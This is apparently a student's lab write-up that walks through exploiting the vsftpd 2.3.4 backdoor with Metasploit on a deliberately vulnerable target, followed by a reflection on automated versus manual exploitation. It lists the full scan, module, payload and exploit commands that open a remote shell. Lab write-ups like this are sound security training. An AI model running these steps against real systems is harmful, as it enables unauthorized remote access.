

---

# ✅ **Deliverable 3 — Metasploit Usage Documentation & Reflection**

## **Metasploit Usage Documentation**

To complete the second part of the lab, I used Metasploit to gain a foothold on a secondary target. After performing initial enumeration with Nmap and basic HTTP analysis, I selected a known-vulnerable service to exploit. I chose to use a Metasploitable2-style service (vsftpd 2.3.4 backdoor) because it is intentionally vulnerable and provides clear, reliable results for learning Metasploit’s workflow.

### **Exploit Selection**

I began by scanning the target with:

```
nmap -sV <TARGET_IP>
```

The scan identified the FTP service running **vsftpd 2.3.4**, a well-known version containing a backdoor. To verify available Metasploit modules, I used:

```
search vsftpd
```

This returned:

```
exploit/unix/ftp/vsftpd_234_backdoor
```

I selected this module because:

* It is a confirmed remote code execution exploit
* It requires no authentication
* It is reliable and widely used in instruction
* It provides instant feedback for understanding Metasploit sessions

I loaded the module with:

```
use exploit/unix/ftp/vsftpd_234_backdoor
```

### **Payload Selection**

Metasploit automatically assigned a suitable payload, but I explicitly set a standard reverse shell payload for clarity and stability:

```
set PAYLOAD cmd/unix/interact
```

This payload provides a direct interactive shell to demonstrate command execution clearly.

### **SET Commands Used**

Below are the commands I used to configure and execute the exploit:

```
set RHOSTS <TARGET_IP>
set RPORT 21
set LHOST <MY_KALI_IP>
show options
exploit
```

Once executed, Metasploit returned:

```
[*] Command shell session 1 opened
```

Inside the session, I validated access with:

```
whoami
id
pwd
```

This confirmed the foothold and completed Deliverable 2.

---

# **Reflection: Metasploit vs. Handcrafted Exploits**

Completing this activity highlighted the major differences between using Metasploit and performing manual exploitation such as Dirty COW on Cupcake. Manual privilege escalations require understanding how the vulnerability works internally—how the race condition is triggered, how `/etc/passwd` is manipulated, and how code executes within kernel constraints. This approach is slower and requires deeper technical knowledge, but it builds real understanding of exploitation fundamentals.

Metasploit, on the other hand, abstracts nearly all of this complexity. The framework provides ready-made modules, payloads, and session handling. Instead of needing to write or compile exploit code, the user only needs to configure the correct module options and execute it. This dramatically speeds up the process of obtaining a foothold, especially in a penetration test where time is limited.

The benefit of Metasploit is efficiency and reliability. The downside is that it can lead to “script-kiddie” habits if misused—running tools without understanding the actual vulnerability. From this lab, the biggest takeaway is that automated exploitation tools like Metasploit are extremely powerful, but they are most effective when paired with the underlying knowledge gained from performing manual exploitation techniques.

---
